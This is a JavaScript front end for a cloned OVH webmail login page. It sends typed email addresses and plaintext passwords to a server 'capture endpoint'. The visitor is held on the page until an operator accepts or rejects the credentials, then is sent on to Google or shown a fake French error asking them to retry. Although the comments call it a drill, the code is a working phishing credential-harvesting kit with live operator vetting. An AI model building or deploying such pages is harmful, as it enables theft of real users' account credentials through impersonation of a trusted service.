// Connects the static mirror's login form to the FastAPI capture endpoint.
//
// Drill flow: the visitor types an identifier and a password, the server
// records what was typed, and an administrator accepts or rejects it from
// admin.html. Accepted -> the visitor is sent on to Google. Rejected -> the
// form shows a French error and the visitor may try again.
//
// The captured values stay on the server. Nothing is forwarded anywhere.
(function () {
  "use strict";

  var ACCEPTED_URL = "https://www.google.com";
  var POLL_INTERVAL = 2000;
  var POLL_TIMEOUT = 10 * 60 * 1000;

  function pageName() {
    var parts = window.location.pathname.split("/");
    return parts[parts.length - 1] || "index.html";
  }

  function errorSlot(form) {
    return form.querySelector(".ods-text--error");
  }

  function showError(form, message) {
    var err = errorSlot(form);
    if (err) {
      err.textContent = message;
      err.classList.remove("d-none");
    }
  }

  function clearError(form) {
    var err = errorSlot(form);
    if (err) {
      err.textContent = "";
      err.classList.add("d-none");
    }
  }

  // The OVH button is an <input type="submit">, so its visible label is its
  // value attribute -- not its text content.
  function setBusy(form, busy, label) {
    var button = form.querySelector("#edit-submit, input[type=\"submit\"], button[type=\"submit\"]");
    if (!button) {
      return;
    }
    var isInput = button.tagName === "INPUT";
    if (busy) {
      if (button.getAttribute("data-original-label") === null) {
        button.setAttribute(
          "data-original-label",
          isInput ? button.value : button.textContent.trim()
        );
      }
      button.disabled = true;
      if (label) {
        if (isInput) {
          button.value = label;
        } else {
          button.textContent = label;
        }
      }
    } else {
      button.disabled = false;
      var original = button.getAttribute("data-original-label");
      if (original !== null) {
        if (isInput) {
          button.value = original;
        } else {
          button.textContent = original;
        }
      }
    }
  }

  // The visitor waits here until an administrator decides.
  function waitForDecision(submissionId, form) {
    var deadline = Date.now() + POLL_TIMEOUT;

    function poll() {
      fetch("/api/submission/" + encodeURIComponent(submissionId), {
        headers: { Accept: "application/json" }
      })
        .then(function (res) {
          return res.json();
        })
        .then(function (body) {
          if (!body || !body.ok) {
            setBusy(form, false);
            showError(form, "La connexion a échoué. Veuillez réessayer.");
            return;
          }
          if (body.status === "approved") {
            window.location.href = ACCEPTED_URL;
            return;
          }
          if (body.status === "rejected") {
            setBusy(form, false);
            showError(form, "Identifiant ou mot de passe incorrect. Veuillez réessayer.");
            return;
          }
          if (Date.now() > deadline) {
            setBusy(form, false);
            showError(form, "La vérification a expiré. Veuillez réessayer.");
            return;
          }
          window.setTimeout(poll, POLL_INTERVAL);
        })
        .catch(function () {
          // A dropped connection is not a decision: keep waiting.
          if (Date.now() > deadline) {
            setBusy(form, false);
            showError(form, "La vérification a expiré. Veuillez réessayer.");
            return;
          }
          window.setTimeout(poll, POLL_INTERVAL);
        });
    }

    window.setTimeout(poll, 1000);
  }

  // A drill participant may type anything -- a nickname, a wrong password --
  // so the browser's own field validation is switched off. The empty-field
  // case is still caught, with a French message, in the submit handler.
  function attach(form) {
    form.noValidate = true;
    form.addEventListener("submit", function (event) {
      event.preventDefault();
      clearError(form);

      var email = form.querySelector('[name="email"]');
      var password = form.querySelector('[name="password"]');
      var identifier = email ? email.value.trim() : "";
      var secret = password ? password.value : "";

      if (!identifier || !secret) {
        showError(form, "Veuillez saisir votre identifiant et votre mot de passe.");
        return;
      }

      setBusy(form, true, "Vérification en cours…");

      fetch("/api/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email: identifier,
          password: secret,
          page: pageName()
        })
      })
        .then(function (res) {
          return res.json().then(function (body) {
            return { ok: res.ok, body: body };
          });
        })
        .then(function (result) {
          if (result.ok && result.body && result.body.ok && result.body.id) {
            waitForDecision(result.body.id, form);
          } else {
            setBusy(form, false);
            showError(form, "Adresse e-mail ou mot de passe invalide.");
          }
        })
        .catch(function () {
          setBusy(form, false);
          showError(form, "Une erreur est survenue. Veuillez réessayer.");
        });
    });
  }

  document.addEventListener("DOMContentLoaded", function () {
    var form = document.getElementById("webmail-login-form");
    if (form) {
      attach(form);
    }
  });
})();
